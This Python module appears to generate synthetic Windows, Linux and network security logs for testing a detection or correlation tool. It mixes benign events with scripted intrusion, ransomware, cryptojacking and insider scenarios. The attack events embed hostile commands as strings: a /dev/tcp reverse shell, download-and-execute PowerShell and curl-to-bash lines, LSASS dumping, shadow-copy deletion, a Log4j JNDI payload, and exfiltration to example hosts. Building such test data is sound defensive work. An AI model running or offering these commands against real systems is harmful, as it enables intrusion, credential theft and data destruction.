from __future__ import annotations

import random
from datetime import datetime, timedelta
from typing import Any, Dict, List

Event = Dict[str, Any]

HOST_IPS = {"WS-FIN-07": "10.10.2.17", "WS-HR-03": "10.10.3.21", "WS-DEV-12": "10.10.4.30", "FS-01": "10.10.1.10",
            "DC-01": "10.10.1.5", "SQL-01": "10.10.1.20", "WEB-01": "10.10.5.10", "APP-02": "10.10.5.22"}
WORKSTATIONS = ["WS-FIN-07", "WS-HR-03", "WS-DEV-12"]
USERS = ["jdoe", "asmith", "mlopez", "kpatel", "rchen", "tnguyen"]
ATTACKER, ATTACKER_2 = "198.51.100.23", "198.51.100.77"
C2_IP, EXFIL_IP = "203.0.113.45", "203.0.113.99"
C2_DOMAIN, EXFIL_DOMAIN = "c2-cdn-update.example", "cloud-storage-sync.example"
TUNNEL_DOMAIN = "t.exfil-dns.example"
BENIGN_DOMAINS = ["www.example.com", "update.microsoft.example", "mail.corp.local", "cdn.static-assets.example",
                  "teams.collab.example", "ntp.pool.example", "intranet.corp.local", "news.example.org"]


def ev(t: datetime, kind: str, host: str = "", user: str = "", **fields: Any) -> Event:
    return {"t": t, "kind": kind, "host": host, "user": user, **fields}


class Clock:
    def __init__(self, rng: random.Random, start: datetime) -> None:
        self.rng, self.now = rng, start

    def tick(self, low: float, high: float) -> datetime:
        self.now = self.now + timedelta(seconds=self.rng.uniform(low, high))
        return self.now


def scatter(rng: random.Random, start: datetime, hours: float, count: int) -> List[datetime]:
    return sorted(start + timedelta(seconds=rng.uniform(0, hours * 3600)) for _ in range(count))


# =========================================================== Windows / EDR host family
def windows_benign(rng: random.Random, start: datetime, hours: float, count: int, typo_failures: int = 2) -> List[Event]:
    events: List[Event] = []
    for t in scatter(rng, start, hours, count):
        host, user = rng.choice(WORKSTATIONS), rng.choice(USERS)
        roll = rng.random()
        if roll < 0.18:
            events.append(ev(t, "logon_ok", host, user, src="-", ltype=2))
        elif roll < 0.30:
            events.append(ev(t, "logon_ok", "DC-01", user, src=HOST_IPS[host], ltype=3))
        elif roll < 0.42:
            image = rng.choice(["chrome.exe", "outlook.exe", "teams.exe", "excel.exe", "notepad.exe"])
            events.append(ev(t, "proc", host, user, image=f"C:\\Program Files\\{image}", cmd=image, parent="C:\\Windows\\explorer.exe"))
        elif roll < 0.50:
            events.append(ev(t, "proc", "FS-01", "svc_backup", image="C:\\Program Files\\BackupAgent\\backup.exe",
                             cmd="backup.exe /job nightly /target \\\\nas01\\backups", parent="C:\\Windows\\System32\\services.exe"))
        elif roll < 0.58:
            events.append(ev(t, "proc", host, user, image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                             cmd="powershell.exe -File C:\\Scripts\\Get-DiskReport.ps1", parent="C:\\Windows\\System32\\taskeng.exe"))
        elif roll < 0.66:
            events.append(ev(t, "kerb", "DC-01", user, svc=rng.choice(["HTTP/intranet", "cifs/fs-01", "MSSQLSvc/sql-01"]),
                             enc="0x12", src=HOST_IPS[host]))
        elif roll < 0.76:
            events.append(ev(t, "share", "DC-01", user, src=HOST_IPS[host], share=rng.choice(["\\\\*\\SYSVOL", "\\\\*\\NETLOGON"]), path="C:\\Windows\\SYSVOL"))
        elif roll < 0.84:
            events.append(ev(t, "sched", host, "SYSTEM", task="\\Microsoft\\Windows\\UpdateOrchestrator\\Schedule Scan", cmd="usoclient.exe StartScan"))
        elif roll < 0.90:
            events.append(ev(t, "svc_install", host, "", name="GoogleUpdater", path="C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe"))
        else:
            events.append(ev(t, "proc", host, user, image="C:\\Windows\\System32\\svchost.exe", cmd="svchost.exe -k netsvcs -p", parent="C:\\Windows\\System32\\services.exe"))
    for t in scatter(rng, start, hours, typo_failures):
        events.append(ev(t, "logon_fail", rng.choice(WORKSTATIONS), rng.choice(USERS), src="-", ltype=2))
    return events


def windows_intrusion(rng: random.Random, start: datetime) -> List[Event]:
    """Story A: brute force -> PowerShell -> discovery -> LSASS -> PsExec -> staging -> exfil -> log clear."""
    clock, out = Clock(rng, start), []
    victim, server, user, svc = "WS-FIN-07", "FS-01", "jdoe", "svc_backup"
    for _ in range(38):
        out.append(ev(clock.tick(1, 5), "logon_fail", victim, rng.choice(["administrator", "jdoe", "admin", "svc_backup"]), src=ATTACKER, ltype=3))
    out.append(ev(clock.tick(2, 6), "logon_ok", victim, user, src=ATTACKER, ltype=3))
    ps = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
    out.append(ev(clock.tick(60, 200), "proc", victim, user, image=ps, parent="C:\\Windows\\System32\\cmd.exe",
                  cmd="powershell.exe -nop -w hidden -enc JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAA="))
    out.append(ev(clock.tick(1, 5), "ps_block", victim, user, text="IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.45/a.ps1')"))
    out.append(ev(clock.tick(30, 90), "reg_set", victim, user, image=ps, key="HKU\\S-1-5-21\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
                  value="powershell.exe -w hidden -File C:\\Users\\Public\\u.ps1"))
    for cmd in ("net user /domain", "net group \"Domain Admins\" /domain", "nltest /dclist:corp.local", "systeminfo"):
        out.append(ev(clock.tick(20, 80), "proc", victim, user, image="C:\\Windows\\System32\\cmd.exe", cmd=cmd, parent=ps))
    out.append(ev(clock.tick(120, 400), "proc", victim, user, image="C:\\Tools\\procdump.exe", cmd="procdump.exe -accepteula -ma lsass.exe C:\\Windows\\Temp\\l.dmp", parent=ps))
    out.append(ev(clock.tick(0, 1), "lsass_access", victim, user, image="C:\\Tools\\procdump.exe"))
    out.append(ev(clock.tick(300, 900), "proc", victim, svc, image="C:\\Tools\\PsExec.exe", cmd="psexec.exe \\\\FS-01 -s cmd.exe", parent=ps))
    out.append(ev(clock.tick(2, 6), "logon_ok", server, svc, src=HOST_IPS[victim], ltype=3))
    out.append(ev(clock.tick(1, 3), "share", server, svc, src=HOST_IPS[victim], share="\\\\*\\ADMIN$", path="C:\\Windows"))
    out.append(ev(clock.tick(1, 3), "svc_install", server, "", name="PSEXESVC", path="%SystemRoot%\\PSEXESVC.exe"))
    out.append(ev(clock.tick(60, 180), "proc", server, svc, image="C:\\Windows\\System32\\cmd.exe", cmd="cmd.exe /c dir /s /b D:\\Finance\\*.xlsx", parent="C:\\Windows\\PSEXESVC.exe"))
    out.append(ev(clock.tick(60, 240), "proc", server, svc, image="C:\\Tools\\7z.exe", cmd="7z.exe a -pS3cretPass C:\\ProgramData\\stage\\fin.7z D:\\Finance", parent="C:\\Windows\\System32\\cmd.exe"))
    out.append(ev(clock.tick(60, 200), "proc", server, svc, image="C:\\Windows\\System32\\certutil.exe",
                  cmd="certutil.exe -urlcache -f http://203.0.113.45/svc.exe C:\\Windows\\Temp\\svc.exe", parent="C:\\Windows\\System32\\cmd.exe"))
    out.append(ev(clock.tick(2, 8), "net_conn", server, svc, image="C:\\Windows\\Temp\\svc.exe", dst=C2_IP, dport=443, src=HOST_IPS[server]))
    out.append(ev(clock.tick(120, 400), "proc", server, svc, image="C:\\Tools\\rclone.exe", cmd="rclone.exe copy C:\\ProgramData\\stage mega:exfil --transfers 4", parent="C:\\Windows\\System32\\cmd.exe"))
    out.append(ev(clock.tick(60, 300), "log_clear", server, svc))
    return out


def windows_ransomware(rng: random.Random, start: datetime) -> List[Event]:
    """Story B: credential theft -> mass PsExec -> defence evasion -> backup destruction -> encryption."""
    clock, out = Clock(rng, start), []
    host, user, ps = "WS-HR-03", "kpatel", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
    out.append(ev(clock.tick(1, 3), "logon_ok", host, user, src=ATTACKER_2, ltype=10))
    out.append(ev(clock.tick(40, 120), "proc", host, user, image=ps, parent="C:\\Windows\\explorer.exe",
                  cmd="powershell.exe -ep bypass -nop -c IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.45/r.ps1')"))
    out.append(ev(clock.tick(60, 200), "proc", host, user, image=ps, parent="C:\\Windows\\System32\\cmd.exe",
                  cmd="powershell.exe Set-MpPreference -DisableRealtimeMonitoring $true"))
    out.append(ev(clock.tick(60, 200), "proc", host, user, image="C:\\Users\\Public\\m.exe", parent=ps,
                  cmd="m.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" exit"))
    out.append(ev(clock.tick(30, 90), "proc", host, user, image="C:\\Windows\\System32\\net.exe", cmd="net view /domain", parent=ps))
    for target in ("FS-01", "SQL-01", "APP-02", "WEB-01"):
        out.append(ev(clock.tick(20, 60), "proc", host, "svc_backup", image="C:\\Tools\\PsExec.exe",
                      cmd=f"psexec.exe \\\\{target} -s -d C:\\Windows\\Temp\\enc.exe", parent=ps))
        out.append(ev(clock.tick(1, 3), "share", target, "svc_backup", src=HOST_IPS[host], share="\\\\*\\ADMIN$", path="C:\\Windows"))
    out.append(ev(clock.tick(120, 300), "proc", "FS-01", "svc_backup", image="C:\\Tools\\rclone.exe", cmd="rclone.exe sync D:\\Shares mega:backup-drop", parent="C:\\Windows\\System32\\cmd.exe"))
    for cmd in ("vssadmin.exe delete shadows /all /quiet", "wbadmin.exe delete catalog -quiet", "bcdedit.exe /set {default} recoveryenabled no"):
        out.append(ev(clock.tick(5, 25), "proc", "FS-01", "svc_backup", image="C:\\Windows\\System32\\cmd.exe", cmd=cmd, parent="C:\\Windows\\Temp\\enc.exe"))
    for service in ("MSSQLSERVER", "VeeamBackupSvc"):
        out.append(ev(clock.tick(3, 10), "proc", "SQL-01", "svc_backup", image="C:\\Windows\\System32\\net.exe", cmd=f"net stop {service} /y", parent="C:\\Windows\\Temp\\enc.exe"))
    for name in ("budget.xlsx.lockbit", "payroll.docx.lockbit", "contracts.pdf.lockbit"):
        out.append(ev(clock.tick(0.2, 1.5), "file_create", "FS-01", "svc_backup", image="C:\\Windows\\Temp\\enc.exe", path=f"D:\\Shares\\Finance\\{name}"))
    out.append(ev(clock.tick(1, 3), "file_create", "FS-01", "svc_backup", image="C:\\Windows\\Temp\\enc.exe", path="D:\\Shares\\HOW_TO_DECRYPT.txt"))
    return out


def windows_web_compromise(rng: random.Random, start: datetime) -> List[Event]:
    """Story C: IIS worker process spawns shells -> persistence -> account creation -> log clearing."""
    clock, out = Clock(rng, start), []
    host, pool = "WEB-01", "C:\\Windows\\System32\\inetsrv\\w3wp.exe"
    cmd_exe = "C:\\Windows\\System32\\cmd.exe"
    out.append(ev(clock.tick(1, 3), "proc", host, "iis_apppool", image=cmd_exe, cmd="cmd.exe /c whoami", parent=pool))
    out.append(ev(clock.tick(20, 60), "proc", host, "iis_apppool", image=cmd_exe, cmd="cmd.exe /c certutil -urlcache -f http://203.0.113.45/p.exe C:\\Windows\\Temp\\p.exe", parent=pool))
    out.append(ev(clock.tick(30, 90), "proc", host, "iis_apppool", image="C:\\Windows\\Temp\\p.exe", cmd="p.exe -i", parent=cmd_exe))
    out.append(ev(clock.tick(40, 120), "proc", host, "iis_apppool", image="C:\\Windows\\System32\\net.exe", cmd="net user support$ Passw0rd! /add", parent=cmd_exe))
    out.append(ev(clock.tick(2, 8), "proc", host, "iis_apppool", image="C:\\Windows\\System32\\net.exe", cmd="net localgroup administrators support$ /add", parent=cmd_exe))
    out.append(ev(clock.tick(60, 200), "proc", host, "support$", image="C:\\Windows\\System32\\schtasks.exe",
                  cmd="schtasks /create /tn Updater /tr \"powershell -w hidden -enc SQBFAFgA\" /sc minute /mo 30", parent=cmd_exe))
    out.append(ev(clock.tick(120, 300), "proc", host, "support$", image="C:\\Windows\\System32\\wevtutil.exe", cmd="wevtutil cl Security", parent=cmd_exe))
    out.append(ev(clock.tick(1, 3), "log_clear", host, "support$"))
    return out


def windows_longdwell(rng: random.Random, start: datetime) -> List[Event]:
    """Story D: multi-day intrusion; gaps stay under the 24 h session gap."""
    out, t = [], start
    def step(hours: float) -> datetime:
        nonlocal t
        t = t + timedelta(hours=hours, minutes=rng.randint(0, 40))
        return t
    web, fs, user = "WEB-01", "FS-01", "svc_web"
    out.append(ev(step(0), "proc", web, user, image="C:\\Windows\\System32\\cmd.exe", cmd="cmd.exe /c whoami", parent="C:\\Windows\\System32\\inetsrv\\w3wp.exe"))
    out.append(ev(step(16), "svc_install", web, "", name="MSUpdateSvc", path="C:\\ProgramData\\msupdate\\svc.exe"))
    out.append(ev(step(20), "proc", web, user, image="C:\\ProgramData\\msupdate\\d.exe", cmd="d.exe -ma lsass.exe C:\\ProgramData\\msupdate\\l.dmp -accepteula procdump lsass", parent="C:\\Windows\\System32\\cmd.exe"))
    out.append(ev(step(18), "proc", web, user, image="C:\\Windows\\System32\\net.exe", cmd="net view /domain", parent="C:\\Windows\\System32\\cmd.exe"))
    out.append(ev(step(22), "proc", web, "svc_sql", image="C:\\Tools\\PsExec.exe", cmd="psexec.exe \\\\FS-01 -s cmd.exe", parent="C:\\Windows\\System32\\cmd.exe"))
    out.append(ev(step(1), "share", fs, "svc_sql", src=HOST_IPS[web], share="\\\\*\\ADMIN$", path="C:\\Windows"))
    out.append(ev(step(20), "proc", fs, "svc_sql", image="C:\\Windows\\System32\\findstr.exe", cmd="findstr /si password D:\\Engineering\\*.txt", parent="C:\\Windows\\System32\\cmd.exe"))
    out.append(ev(step(19), "proc", fs, "svc_sql", image="C:\\Tools\\7z.exe", cmd="7z.exe a -p!x9 C:\\ProgramData\\msupdate\\staging\\d.7z D:\\Engineering", parent="C:\\Windows\\System32\\cmd.exe"))
    out.append(ev(step(21), "proc", fs, "svc_sql", image="C:\\Windows\\System32\\curl.exe", cmd="curl -T C:\\ProgramData\\msupdate\\staging\\d.7z ftp://203.0.113.99/in/", parent="C:\\Windows\\System32\\cmd.exe"))
    return out


# =========================================================== Linux family
def linux_benign(rng: random.Random, start: datetime, hours: float, count: int, typo_failures: int = 2) -> List[Event]:
    servers = ["app-srv-01", "db-srv-01", "web-srv-01"]
    out: List[Event] = []
    for t in scatter(rng, start, hours, count):
        host, roll = rng.choice(servers), rng.random()
        if roll < 0.22:
            out.append(ev(t, "ssh_ok", host, "deploy", src=rng.choice(["10.10.4.30", "10.10.4.31"]), method="publickey"))
        elif roll < 0.42:
            out.append(ev(t, "cron", host, "root", cmd=rng.choice(["/usr/local/bin/backup.sh", "/usr/sbin/logrotate /etc/logrotate.conf", "run-parts /etc/cron.hourly"])))
        elif roll < 0.54:
            out.append(ev(t, "sudo", host, "deploy", cmd=rng.choice(["/usr/bin/apt update", "/usr/bin/systemctl restart nginx", "/usr/bin/journalctl -u app"])))
        elif roll < 0.70:
            out.append(ev(t, "svc", host, "", msg=rng.choice(["Started Daily apt download activities.", "Started Session 42 of user deploy.", "Reloaded nginx.service.", "Started Rotate log files."])))
        elif roll < 0.86:
            out.append(ev(t, "ufw", host, "", src=f"203.0.113.{rng.randint(100, 200)}", dst=HOST_IPS["WEB-01"], dport=rng.choice([23, 3389, 8080, 5900]), proto="TCP"))
        else:
            out.append(ev(t, "exec", host, "deploy", cmd=rng.choice(["ls -la /var/www", "df -h", "tail -n 50 /var/log/nginx/error.log", "rsync -a /srv/app/ backup01:/srv/app/"])))
    for t in scatter(rng, start, hours, typo_failures):
        out.append(ev(t, "ssh_fail", rng.choice(servers), "deploy", src="10.10.4.30", port=rng.randint(40000, 60000)))
    return out


def linux_intrusion(rng: random.Random, start: datetime) -> List[Event]:
    """Story A: SSH brute force -> payload -> reverse shell -> cron -> shadow -> archive -> scp -> history wipe."""
    clock, out, host = Clock(rng, start), [], "web-srv-01"
    for user in ["admin", "root", "ubuntu", "test", "oracle", "postgres", "deploy"] * 4:
        out.append(ev(clock.tick(1, 4), "ssh_fail", host, user, src=ATTACKER_2, port=rng.randint(30000, 60000)))
    out.append(ev(clock.tick(2, 5), "ssh_ok", host, "root", src=ATTACKER_2, method="password"))
    for cmd in ("wget http://203.0.113.45/x.sh -O /tmp/.x/x.sh",
                "bash -i >& /dev/tcp/203.0.113.45/4444 0>&1",
                "(crontab -l; echo \"*/5 * * * * curl -s http://203.0.113.45/u.sh | bash\") | crontab -",
                "cat /etc/shadow",
                "tar czf /tmp/.x/data.tgz /var/www/html/uploads /home",
                "scp /tmp/.x/data.tgz backup@203.0.113.99:/in/",
                "history -c"):
        out.append(ev(clock.tick(30, 240), "exec", host, "root", cmd=cmd))
    return out


def linux_cryptojack(rng: random.Random, start: datetime) -> List[Event]:
    """Story B: web app exploited -> miner + persistence."""
    clock, out, host = Clock(rng, start), [], "web-srv-01"
    for cmd in ("wget http://203.0.113.45/xm.tgz -O /tmp/xm.tgz", "sh -i", "systemctl stop falcon-sensor",
                "(crontab -l; echo \"*/10 * * * * wget -q http://203.0.113.45/k.sh -O- | bash\") | crontab -",
                "/tmp/xmrig --donate-level 1 -o stratum+tcp://pool.example:3333", "history -c"):
        out.append(ev(clock.tick(20, 120), "exec", host, "www-data", cmd=cmd, spawned=True))
    return out


def linux_recon(rng: random.Random, start: datetime) -> List[Event]:
    """Story C: noisy brute force that never succeeds (should NOT become a chain)."""
    clock, out = Clock(rng, start), []
    for _ in range(45):
        out.append(ev(clock.tick(1, 6), "ssh_fail", "web-srv-01", rng.choice(["root", "admin", "git", "user"]), src=ATTACKER, port=rng.randint(30000, 60000)))
    for port in (21, 22, 23, 25, 80, 110, 143, 443, 445, 3306, 3389):
        out.append(ev(clock.tick(0.2, 1), "ufw", "web-srv-01", "", src=ATTACKER, dst=HOST_IPS["WEB-01"], dport=port, proto="TCP"))
    return out


def linux_insider(rng: random.Random, start: datetime) -> List[Event]:
    """Story D: insider on a database server, actions spread over ~2 days."""
    out, t, host = [], start, "db-srv-01"
    def step(hours: float) -> datetime:
        nonlocal t
        t = t + timedelta(hours=hours, minutes=rng.randint(0, 30))
        return t
    out.append(ev(step(0), "ssh_ok", host, "dbadmin", src="10.10.3.21", method="password"))
    for hours, cmd in ((1, "find / -name id_rsa -o -name '*.pem' 2>/dev/null"), (6, "cat /etc/shadow"),
                       (14, "tar czf /tmp/.cache/customers.tgz /var/lib/mysql-dump"),
                       (12, "scp /tmp/.cache/customers.tgz dropper@203.0.113.99:/in/"), (1, "history -c")):
        out.append(ev(step(hours), "exec", host, "dbadmin", cmd=cmd))
    return out


# =========================================================== Network family
SIGS = {
    "scan_ssh": ("ET SCAN Potential SSH Scan", "Attempted Information Leak", 2, "Port Scan Detected"),
    "scan_nmap": ("ET SCAN Nmap Scripting Engine User-Agent Detected", "Web Application Attack", 2, "Nmap Scan Detected"),
    "brute": ("ET POLICY Repeated SSH Login Failures - Brute Force", "Attempted Administrator Privilege Gain", 2, "SSH Brute Force Attempt"),
    "sqli": ("ET WEB_SERVER SQL Injection Attempt - UNION SELECT in URI", "Web Application Attack", 1, "SQL Injection Attempt"),
    "log4j": ("ET EXPLOIT Apache Log4j RCE Attempt (CVE-2021-44228) jndi:ldap", "Attempted Administrator Privilege Gain", 1, "Apache Log4j RCE Attempt"),
    "webshell": ("ET WEB_SERVER Webshell Access - cmd.jsp", "Web Application Attack", 1, "Web Shell Activity Detected"),
    "c2": ("ET MALWARE Cobalt Strike Beacon Observed", "A Network Trojan was detected", 1, "Cobalt Strike Beacon Activity"),
    "dns_tunnel": ("ET DNS Excessive TXT Queries - Possible DNS Tunnel", "Potentially Bad Traffic", 2, "DNS Tunneling Detected"),
    "smb_admin": ("ET POLICY SMB Admin Share Access - PsExec Service Activity", "Potential Corporate Privacy Violation", 2, "SMB Admin Share Access Anomaly"),
    "exfil": ("ET POLICY Suspicious Large HTTP POST - Data Exfiltration", "A Network Trojan was detected", 1, "Large Outbound Transfer To Cloud Storage"),
    "mega": ("ET POLICY Mega.nz File Sharing Upload Observed", "Potential Corporate Privacy Violation", 2, "Cloud Storage Upload (mega.nz)"),
}


def alert(t: datetime, key: str, src: str, dst: str, sport: int, dport: int, proto: str = "TCP", **extra: Any) -> Event:
    signature, category, severity, threat = SIGS[key]
    return ev(t, "alert", sig=signature, cat=category, sev=severity, threat=threat, src=src, dst=dst,
              sport=sport, dport=dport, proto=proto, **extra)


def network_benign(rng: random.Random, start: datetime, hours: float, count: int) -> List[Event]:
    out: List[Event] = []
    for t in scatter(rng, start, hours, count):
        host = rng.choice(WORKSTATIONS)
        src, roll, port = HOST_IPS[host], rng.random(), rng.randint(40000, 65000)
        if roll < 0.28:
            out.append(ev(t, "dns", src=src, dst="10.10.1.5", qname=rng.choice(BENIGN_DOMAINS), qtype="A", dport=53, sport=port))
        elif roll < 0.50:
            domain = rng.choice(BENIGN_DOMAINS)
            out.append(ev(t, "http", src=src, dst="198.51.100.10", sport=port, dport=80, method="GET", host=domain,
                          url=rng.choice(["/", "/index.html", "/static/app.js", "/news"]), ua="Mozilla/5.0 (Windows NT 10.0; Win64; x64)", status=200))
        elif roll < 0.68:
            out.append(ev(t, "tls", src=src, dst="198.51.100.11", sport=port, dport=443, sni=rng.choice(BENIGN_DOMAINS)))
        elif roll < 0.80:
            out.append(ev(t, "flow", src="10.10.1.10", dst="10.10.1.30", sport=port, dport=445, proto="TCP", app="smb", rule="Allow-Internal-SMB",
                          bytes_ts=rng.randint(2000, 90000), bytes_tc=rng.randint(2000, 400000)))
        elif roll < 0.90:
            out.append(ev(t, "flow", src="10.10.1.40", dst="10.10.1.10", sport=port, dport=161, proto="UDP", app="snmp", rule="Allow-Monitoring",
                          bytes_ts=rng.randint(200, 900), bytes_tc=rng.randint(200, 1500)))
        else:
            out.append(ev(t, "flow", src="10.10.1.10", dst="10.10.1.50", sport=port, dport=873, proto="TCP", app="rsync", rule="Allow-Backup",
                          bytes_ts=rng.randint(10_000_000, 60_000_000), bytes_tc=rng.randint(1000, 9000)))
    return out


def network_intrusion(rng: random.Random, start: datetime) -> List[Event]:
    """Story A: scan -> SQLi -> web shell -> C2 beacons -> SMB lateral -> DNS tunnel -> large exfil."""
    clock, out, web, fs = Clock(rng, start), [], HOST_IPS["WEB-01"], HOST_IPS["FS-01"]
    for _ in range(14):
        out.append(alert(clock.tick(0.5, 3), rng.choice(["scan_ssh", "scan_nmap"]), ATTACKER, web, rng.randint(30000, 60000), rng.choice([22, 80, 443, 8080])))
    for _ in range(6):
        out.append(alert(clock.tick(2, 10), "sqli", ATTACKER, web, rng.randint(30000, 60000), 443,
                         http=dict(host="shop.corp.example", url="/product.php?id=1%20UNION%20SELECT%20username,password%20FROM%20users", method="GET", ua="sqlmap/1.7", status=200)))
    out.append(alert(clock.tick(60, 180), "webshell", ATTACKER, web, 51044, 443, http=dict(host="shop.corp.example", url="/uploads/cmd.jsp?cmd=whoami", method="POST", ua="curl/8.1", status=200)))
    for _ in range(12):
        out.append(alert(clock.tick(55, 65), "c2", web, C2_IP, rng.randint(40000, 60000), 443))
    out.append(alert(clock.tick(300, 600), "smb_admin", web, fs, 49811, 445))
    for _ in range(10):
        out.append(ev(clock.tick(2, 8), "dns", src=fs, dst="10.10.1.5", sport=rng.randint(40000, 60000), dport=53,
                      qname=f"{''.join(rng.choice('abcdef0123456789') for _ in range(38))}.{TUNNEL_DOMAIN}", qtype="TXT"))
    out.append(alert(clock.tick(30, 90), "dns_tunnel", fs, "10.10.1.5", 51820, 53, "UDP"))
    out.append(alert(clock.tick(300, 900), "exfil", fs, EXFIL_IP, 50122, 443, bytes_out=2_147_000_000))
    return out


def network_ransomware(rng: random.Random, start: datetime) -> List[Event]:
    clock, out, web = Clock(rng, start), [], HOST_IPS["WEB-01"]
    for _ in range(18):
        out.append(alert(clock.tick(1, 4), "brute", ATTACKER_2, web, rng.randint(30000, 60000), 22))
    for _ in range(8):
        out.append(alert(clock.tick(55, 65), "c2", web, C2_IP, rng.randint(40000, 60000), 443))
    for target in ("FS-01", "SQL-01", "APP-02", "DC-01"):
        out.append(alert(clock.tick(20, 80), "smb_admin", web, HOST_IPS[target], rng.randint(40000, 60000), 445))
    out.append(alert(clock.tick(120, 300), "mega", HOST_IPS["FS-01"], "203.0.113.120", 50333, 443, bytes_out=780_000_000))
    return out


def network_recon(rng: random.Random, start: datetime) -> List[Event]:
    """Story C: noisy reconnaissance and blocked exploits only (no chain)."""
    clock, out, web = Clock(rng, start), [], HOST_IPS["WEB-01"]
    for _ in range(40):
        out.append(alert(clock.tick(0.3, 2), rng.choice(["scan_ssh", "scan_nmap"]), ATTACKER, web, rng.randint(30000, 60000), rng.choice([22, 23, 80, 443, 3389, 8080])))
    for _ in range(5):
        out.append(alert(clock.tick(2, 8), "log4j", ATTACKER, web, rng.randint(30000, 60000), 8080,
                         http=dict(host="app.corp.example", url="/", method="GET", ua="${jndi:ldap://203.0.113.45/a}", status=403), blocked=True))
    return out


def network_longdwell(rng: random.Random, start: datetime) -> List[Event]:
    out, t, web, fs = [], start, HOST_IPS["WEB-01"], HOST_IPS["FS-01"]
    def step(hours: float) -> datetime:
        nonlocal t
        t = t + timedelta(hours=hours, minutes=rng.randint(0, 40))
        return t
    out.append(alert(step(0), "log4j", ATTACKER, web, 51001, 8080, http=dict(host="app.corp.example", url="/api", method="POST", ua="${jndi:ldap://203.0.113.45/a}", status=200)))
    for _ in range(6):
        out.append(alert(step(3), "c2", web, C2_IP, rng.randint(40000, 60000), 443))
    out.append(alert(step(10), "smb_admin", web, fs, 49900, 445))
    out.append(alert(step(12), "dns_tunnel", fs, "10.10.1.5", 51821, 53, "UDP"))
    out.append(alert(step(14), "exfil", fs, EXFIL_IP, 50123, 443, bytes_out=900_000_000))
    return out
